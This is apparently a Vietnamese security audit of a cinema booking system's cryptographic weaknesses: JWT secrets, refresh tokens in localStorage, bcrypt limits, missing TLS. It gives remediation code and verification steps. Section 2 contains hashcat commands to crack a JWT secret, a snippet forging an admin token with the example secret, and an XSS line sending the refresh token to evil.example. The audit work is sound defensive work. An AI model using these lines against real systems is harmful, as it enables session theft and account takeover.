# A04:2025 — Cryptographic Failures

> [← Tổng quan](00-tong-quan.md) · Mức rủi ro chung của hệ thống ở hạng mục này: **TRUNG BÌNH**

## 1. Tóm tắt hạng mục

Hạng mục này gồm các lỗi khi **bảo vệ dữ liệu nhạy cảm bằng mật mã**: không mã hóa, mã hóa sai, dùng thuật
toán yếu, quản lý khóa kém, hoặc sinh số ngẫu nhiên không an toàn. Đây là nhóm có tỉ lệ xuất hiện trung bình
cao nhất (3,80%).

Dữ liệu nhạy cảm trong hệ thống đặt vé:

| Dữ liệu | Ở đâu | Cần bảo vệ thế nào |
|---|---|---|
| Mật khẩu | Bảng `users.password` | Băm một chiều chậm (bcrypt/argon2) |
| Refresh token | Bảng `users.refresh_token`, `localStorage` | Băm trước khi lưu; không để JS đọc được |
| Access token (JWT) | `localStorage`, header | Ký bằng khóa mạnh; truyền qua TLS |
| Khóa bí mật (`JWT_SECRET`, `VNPAY_HASH_SECRET`, Cloudinary, SMTP) | `.env` | Không commit; đủ entropy; xoay vòng |
| Thông tin cá nhân (email, SĐT, lịch sử vé) | DB, đường truyền | TLS; phân quyền (A01) |

## 2. Phương pháp tấn công áp dụng vào hệ thống

### 2.1. Bẻ khóa ký JWT offline

JWT dùng HS256: chữ ký là `HMAC-SHA256(header.payload, JWT_SECRET)`. Có **một** token hợp lệ bất kỳ (của
chính mình) là kẻ tấn công thử được khóa offline, không cần gửi request nào tới server:

```bash
hashcat -m 16500 token.txt rockyou.txt          # thử từ điển
hashcat -m 16500 token.txt -a 3 '?a?a?a?a?a?a'  # vét cạn khóa ngắn
```

Tìm ra khóa thì tự ký được token cho bất kỳ `sub` (username) nào, kể cả admin:

```js
jwt.sign({}, 'your-very-secure-secret-key-that-is-at-least-32-characters-long-2026',
         { subject: 'admin', algorithm: 'HS256', expiresIn: '1y' });
```

Ví dụ trên dùng **chính giá trị mẫu trong `.env.example`**. Sinh viên/nhóm khác sao chép `.env.example`
thành `.env` mà không đổi thì khóa ký là **công khai trên GitHub**. Server không kiểm tra độ dài hay giá
trị mặc định của khóa.

### 2.2. Đánh cắp token qua XSS

Cả access token và refresh token nằm trong `localStorage`, mọi script chạy trên trang đều đọc được. Một lỗi
XSS bất kỳ (A05), hoặc một thư viện npm bị chiếm (A03), là đủ:

```js
fetch('https://evil.example/c?r=' + localStorage.refreshToken);
```

Refresh token sống **7 ngày** (khi chọn "Ghi nhớ"), nên kẻ tấn công duy trì phiên của nạn nhân suốt 7 ngày.

### 2.3. Lộ cơ sở dữ liệu → lộ phiên đăng nhập

Refresh token lưu **nguyên văn** trong cột `users.refresh_token`. Ai đọc được DB (bản backup bị lộ, SQL
injection ở một hệ thống dùng chung DB, nhân viên nội bộ) thì có thể gọi `POST /api/auth/refresh` để lấy
access token hợp lệ cho **mọi** người dùng, không cần bẻ mật khẩu.

### 2.4. Nghe lén trên đường truyền

Mọi URL đều là `http://` (xem A02-3). Trên mạng dùng chung, mật khẩu trong body `POST /api/auth/login` và
token trong header bị đọc dạng rõ.

### 2.5. Băm mật khẩu: bcrypt và giới hạn 72 byte

bcrypt chỉ dùng **72 byte đầu** của mật khẩu. Hệ thống không cảnh báo hay chặn mật khẩu dài hơn, nên hai mật
khẩu dài khác nhau chỉ ở phần sau byte 72 được coi là giống nhau. Hiện tại rủi ro này bị che bởi một lỗi
khác: đăng nhập từ chối mật khẩu > 30 ký tự (xem A07).

## 3. Hệ thống đã có gì

| # | Biện pháp | Vị trí |
|---|---|---|
| 1 | Mật khẩu băm bằng **bcrypt** (có salt ngẫu nhiên, cost 10) | [java-compat.ts:212-217](../../backend-nodejs/src/modules/account/common/java-compat.ts#L212-L217) |
| 2 | JWT **ghim thuật toán** khi xác minh (`algorithms: ['HS256']`) → chặn tấn công `alg: none` và nhầm lẫn thuật toán | [jwt.util.ts:28, 33](../../backend-nodejs/src/auth/jwt.util.ts#L28) |
| 3 | Khóa JWT đọc từ biến môi trường, **không có giá trị mặc định** trong code | [config.ts:21](../../backend-nodejs/src/config.ts#L21) |
| 4 | Access token sống ngắn (3 phút) → giới hạn thời gian dùng token bị lộ | [jwt.util.ts:12-15](../../backend-nodejs/src/auth/jwt.util.ts#L12-L15) |
| 5 | Token xác thực email sinh bằng `crypto.randomUUID()` (CSPRNG, 122 bit) | [user.service.ts:155](../../backend-nodejs/src/modules/account/user/user.service.ts#L155) |
| 6 | URL thanh toán gửi sang VNPay được ký **HMAC-SHA512** bằng `crypto` chuẩn của Node | [vnpay.config.ts:62-65](../../backend-nodejs/src/modules/account/payment/vnpay.config.ts#L62-L65); [payment.service.ts:152](../../backend-nodejs/src/modules/account/payment/payment.service.ts#L152) |
| 7 | API hồ sơ trả về DTO đã bỏ `password` và `refreshToken` | [user-response.ts:25-36](../../backend-nodejs/src/modules/account/user/dto/user-response.ts#L25-L36) |
| 8 | Bí mật không bị commit (`.env` trong `.gitignore`, chưa từng có trong lịch sử git) | `backend-nodejs/.gitignore:3` |

## 4. Hệ thống chưa có gì

| ID | Thiếu sót | Vị trí | Mức độ |
|---|---|---|---|
| A04-1 | Access token và refresh token lưu trong `localStorage` → XSS đọc được | [LogIn.jsx:46-47](../../frontend-reactjs/src/pages/auth/LogIn.jsx#L46-L47); [axiosClient.js:16, 44, 53](../../frontend-reactjs/src/api/axiosClient.js#L16) | Cao |
| A04-2 | Refresh token lưu **nguyên văn** trong DB và tra cứu bằng so sánh bằng | [user.entity.ts:34-35](../../backend-nodejs/src/entities/user.entity.ts#L34-L35); [auth.controller.ts:121](../../backend-nodejs/src/modules/account/auth/auth.controller.ts#L121) | Cao |
| A04-3 | Không kiểm tra độ mạnh của `JWT_SECRET` (độ dài, khác giá trị mẫu); `.env.example` chứa một chuỗi đoán được, dễ bị dùng nguyên | [config.ts:21](../../backend-nodejs/src/config.ts#L21); `backend-nodejs/.env.example:5` | Cao |
| A04-4 | Không có TLS cho cả frontend và API | [axiosClient.js:3](../../frontend-reactjs/src/api/axiosClient.js#L3); [config.ts:17](../../backend-nodejs/src/config.ts#L17) | Cao (khi triển khai) |
| A04-5 | `User.toJSON()` vẫn chứa `password` và `refreshToken`: chỉ cần một chỗ trả entity `User` thô ra API là lộ hash và token | [user.entity.ts:70-73](../../backend-nodejs/src/entities/user.entity.ts#L70-L73) | Trung bình |
| A04-6 | bcrypt cost 10 (mức tối thiểu OWASP khuyến nghị); không xử lý giới hạn 72 byte | [java-compat.ts:207-216](../../backend-nodejs/src/modules/account/common/java-compat.ts#L207-L216) | Thấp |
| A04-7 | HMAC VNPay trả về chuỗi rỗng khi thiếu khóa (thay vì báo lỗi) → ký sai một cách im lặng | [vnpay.config.ts:63](../../backend-nodejs/src/modules/account/payment/vnpay.config.ts#L63) | Thấp |
| A04-8 | JWT không có `iss`/`aud`/`jti`. Token của backend Spring và NestJS **dùng chung được** (cùng khóa, cùng định dạng), nên lộ khóa ở một hệ thống là lộ cả hai | [jwt.util.ts:5, 22-24](../../backend-nodejs/src/auth/jwt.util.ts#L22-L24) | Thấp |

## 5. Các bước khắc phục

### B1. Kiểm tra độ mạnh khóa khi khởi động (sửa A04-3)

```ts
// backend-nodejs/src/config.ts
const PLACEHOLDERS = ['your-very-secure-secret-key-that-is-at-least-32-characters-long-2026', 'secret', 'changeme'];

get jwtSecret() {
  const s = env('JWT_SECRET');
  if (Buffer.byteLength(s, 'utf8') < 32 || PLACEHOLDERS.includes(s)) {
    throw new Error('JWT_SECRET phải ≥ 32 byte ngẫu nhiên và không được dùng giá trị mẫu');
  }
  return s;
},
```

Sinh khóa đúng cách, và ghi lệnh này vào README thay cho một giá trị mẫu:

```bash
node -e "console.log(require('crypto').randomBytes(48).toString('base64url'))"
```

Nên đổi `.env.example` thành `JWT_SECRET=` (để trống) để server **bắt buộc** người dùng tự sinh.

### B2. Băm refresh token trước khi lưu (sửa A04-2)

Refresh token đã có entropy cao, nên chỉ cần SHA-256 (không cần bcrypt) và vẫn tra cứu được bằng chỉ mục:

```ts
// backend-nodejs/src/auth/token-hash.ts
import { createHash, timingSafeEqual } from 'node:crypto';
export const hashToken = (t: string) => createHash('sha256').update(t).digest('hex');

// auth.controller.ts — khi đăng nhập
user.refreshToken = hashToken(refreshToken);       // DB chỉ giữ hash
await this.userRepository.save(user);
return { accessToken, refreshToken /* bản rõ chỉ trả cho client một lần */ };

// auth.controller.ts — khi refresh
const found = await this.userRepository.findOne({ where: { refreshToken: hashToken(refreshToken) } });
```

Kết hợp với **xoay vòng refresh token** (mỗi lần refresh cấp token mới, hủy token cũ). Nội dung này nằm ở
[A07](A07-authentication-failures.md).

Đã triển khai (backend-nodejs): `src/auth/refresh-token.ts` (`hashToken` = SHA-256 hex, so sánh `timingSafeEqual`);
cột `users.refresh_token_hash` thay cho `refresh_token` (migration `migrations/003-refresh-token-hash.sql`, xóa trắng
token nguyên văn cũ → mọi người đăng nhập lại một lần). User được tìm theo `sub` của JWT đã kiểm chữ ký rồi so hash.
Xoay vòng + phát hiện tái sử dụng: xem A07 B4.

### B3. Chuyển refresh token sang cookie `HttpOnly` (sửa A04-1)

Mục tiêu: JavaScript **không đọc được** refresh token. Access token giữ trong bộ nhớ (biến JS), không ghi
vào `localStorage`.

Backend:

```ts
// npm i cookie-parser
// main.ts
app.use(cookieParser());
app.enableCors({ origin: appConfig.corsOrigins, credentials: true });

// auth.controller.ts — login
res.cookie('rt', refreshToken, {
  httpOnly: true,                // JS không đọc được
  secure: true,                  // chỉ gửi qua HTTPS
  sameSite: 'strict',            // chống CSRF
  path: '/api/auth',             // chỉ gửi kèm khi gọi /api/auth/*
  maxAge: rememberMe ? 7 * 864e5 : 864e5,
});
return { accessToken, role: user.role, data: authUserResponse(user, true) };  // KHÔNG trả refreshToken trong JSON

// refresh: đọc từ cookie thay vì body
const refreshToken = req.cookies?.rt;
```

Frontend:

```js
// frontend-reactjs/src/api/axiosClient.js
let accessToken = null;                                   // chỉ nằm trong bộ nhớ
export const setAccessToken = (t) => { accessToken = t; };

const axiosClient = axios.create({ baseURL: API_BASE_URL, withCredentials: true });
axiosClient.interceptors.request.use((cfg) => {
  if (accessToken) cfg.headers.Authorization = `Bearer ${accessToken}`;
  return cfg;
});
// Khi tải lại trang: gọi POST /api/auth/refresh (cookie tự gửi kèm) để lấy access token mới
```

Cách này vẫn cần chống XSS (A05) và CSP (A02): XSS vẫn **dùng** được phiên trong lúc nạn nhân mở trang,
nhưng không **mang token đi** dùng ở nơi khác được nữa.


Đã triển khai: cookie `refresh_token` `HttpOnly; SameSite=Strict` (env `REFRESH_COOKIE_SAMESITE`, chỉ `strict|lax`);
`Path=/api/auth`; `Secure` theo `REFRESH_COOKIE_SECURE` (bỏ trống = bật khi `NODE_ENV=production`); `maxAge` = thời hạn
còn lại của token. Không dùng `cookie-parser` (đọc header `Cookie` trong `readRefreshCookie`). Login trả `refreshToken: null`
trong JSON; `/refresh` chỉ đọc cookie (bỏ body). CORS `credentials: true` chỉ cho các origin chính xác của `CORS_ORIGINS`.
CSRF: SameSite=Strict + Path hẹp + kiểm tra `Origin` (phải thuộc `CORS_ORIGINS` nếu có) ở `/refresh` và `/logout` → 403;
không thêm CSRF token. Frontend: `axiosClient` `withCredentials`, không còn `localStorage.refreshToken`. Access token
**vẫn** nằm trong `localStorage` (nhiều trang đọc trực tiếp) nhưng chỉ sống 3 phút và bị thu hồi được (A07 B4) — chuyển
hẳn vào bộ nhớ là việc còn lại.

### B4. Không bao giờ để entity lộ trường bí mật (sửa A04-5)

```ts
// backend-nodejs/src/entities/user.entity.ts
import { Exclude } from 'class-transformer';

@Exclude() @Column({ name: 'password' }) password: string;
@Exclude() @Column({ name: 'refresh_token', nullable: true }) refreshToken: string | null;

toJSON() {
  const { password, refreshToken, ...safe } = this as any;   // loại bỏ trước khi serialize
  return safe;
}
```

Khi đọc user để hiển thị, có thể dùng `@Column({ select: false })` cho `password` để TypeORM mặc định không
nạp trường này.

### B5. Tăng cost bcrypt và xử lý giới hạn 72 byte (sửa A04-6)

```ts
import * as bcrypt from 'bcryptjs';
const BCRYPT_COST = 12;                                  // ~250 ms/lần băm trên máy chủ phổ thông

export async function hashPassword(raw: string) {
  if (Buffer.byteLength(raw, 'utf8') > 72) throw new BadRequestException('Mật khẩu tối đa 72 byte');
  return bcrypt.hash(raw, BCRYPT_COST);                  // bản async: không chặn event loop
}
// Khi đăng nhập thành công với hash cũ cost 10 → băm lại cost 12 và lưu (nâng cấp dần)
if (bcrypt.getRounds(user.password) < BCRYPT_COST) user.password = await hashPassword(raw);
```

Lựa chọn tốt hơn cho hệ thống mới là **argon2id** (`npm i argon2`), vì không có giới hạn 72 byte và chống
tấn công bằng GPU tốt hơn.

### B6. Báo lỗi khi thiếu khóa HMAC (sửa A04-7)

```ts
static hmacSHA512(key: string, data: string): string {
  if (!key) throw new Error('VNPAY_HASH_SECRET chưa được cấu hình');
  return createHmac('sha512', key).update(data, 'utf8').digest('hex');
}
```

### B7. Thêm `iss`/`aud` cho JWT (sửa A04-8)

```ts
jwt.sign({}, key, { subject, algorithm: 'HS256', expiresIn, issuer: 'cinema-nestjs', audience: 'cinema-web' });
jwt.verify(token, key, { algorithms: ['HS256'], issuer: 'cinema-nestjs', audience: 'cinema-web' });
```

### B8. TLS (sửa A04-4)

Đặt Nginx/Caddy làm reverse proxy có chứng chỉ Let's Encrypt trước cả frontend và API. Bật HSTS (A02-B1).
Chuyển `VITE_API_URL` sang `https://`.

## 6. Cách kiểm chứng sau khi sửa

```sql
-- Kỳ vọng: refresh_token là chuỗi hex 64 ký tự (SHA-256), không phải JWT "eyJ..."
SELECT username, left(refresh_token, 12) FROM users WHERE refresh_token IS NOT NULL LIMIT 3;
-- Kỳ vọng: hash mới có tiền tố $2a$12$ hoặc $argon2id$
SELECT username, left(password, 7) FROM users LIMIT 3;
```

```bash
JWT_SECRET=short npm run start      # Kỳ vọng: server từ chối khởi động
```

Trên trình duyệt: DevTools → Application → Local Storage không còn `accessToken`/`refreshToken`. Mục
Cookies có `rt` với cờ `HttpOnly`, `Secure`, `SameSite=Strict`.

## Tham khảo

- OWASP A04:2025 — <https://top10.owasp.org/2025/A04_2025-Cryptographic_Failures/>
- OWASP Password Storage Cheat Sheet; JSON Web Token Cheat Sheet; HTML5 Security Cheat Sheet (Local Storage)
- RFC 8725 — JSON Web Token Best Current Practices
